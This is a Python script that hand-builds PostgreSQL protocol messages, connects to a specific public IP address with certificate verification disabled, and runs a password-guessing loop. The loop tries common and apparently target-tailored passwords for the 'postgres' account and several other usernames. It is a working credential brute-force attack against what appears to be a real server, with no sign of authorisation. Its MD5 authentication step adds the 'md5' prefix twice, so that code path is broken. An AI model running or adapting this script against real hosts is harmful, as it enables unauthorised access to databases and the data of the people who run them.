import socket,struct,ssl,hashlib
HOST='145.223.18.198'; PORT=5432
def md5p(pw,u,salt): return 'md5'+hashlib.md5(hashlib.md5((pw+u).encode()).hexdigest().encode()+salt).hexdigest()
def conn(user,pw,db='postgres'):
    raw=socket.create_connection((HOST,PORT),timeout=8)
    raw.sendall(struct.pack('!ii',8,80877103))
    r=raw.recv(1)
    if r!=b'S':
        return 'SSLDECLINED '+repr(r)
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    s=ctx.wrap_socket(raw,server_hostname=HOST)
    params=b'user\x00'+user.encode()+b'\0database\x00'+db.encode()+b'\0\x00'
    s.sendall(struct.pack('!ii',8+len(params),0x00030000)+params)
    d=s.recv(4096)
    if not d: return 'empty'
    t=d[0:1].decode('latin1')
    if t=='E': return 'E '+d[1:140].decode('latin1','replace')
    if t=='R':
        code=struct.unpack('!i',d[5:9])[0]
        if code==5:
            body=('md5'+md5p(pw,user,d[9:13])).encode()+b'\0'
            s.sendall(b'p'+struct.pack('!i',4+len(body))+body)
        elif code==3:
            body=pw.encode()+b'\0'; s.sendall(b'p'+struct.pack('!i',4+len(body))+body)
        elif code==10:
            return 'AUTH-METHOD-SASL '+d[9:80].decode('latin1','replace')
        else: return 'AUTH-'+str(code)
        r2=s.recv(4096)
        if r2[0:1]==b'E': return 'E '+r2[1:140].decode('latin1','replace')
        if r2[0:1]==b'R' and struct.unpack('!i',r2[5:9])[0]==0: return 'AUTH-OK'
        return '? '+repr(r2[:80])
    return '?'+repr(d[:80])
print('probe',conn('postgres','x'))
for pw in ['Manin123*','postgres','password','vanna','finora','karyadata','admin','Manin@2024#','Test123*','123456','redis','Lulu123*']:
    print('postgres',repr(pw),conn('postgres',pw))
for u in ['vanna','finora','karyadata','admin']:
    print(u,conn(u,'Manin123*'))
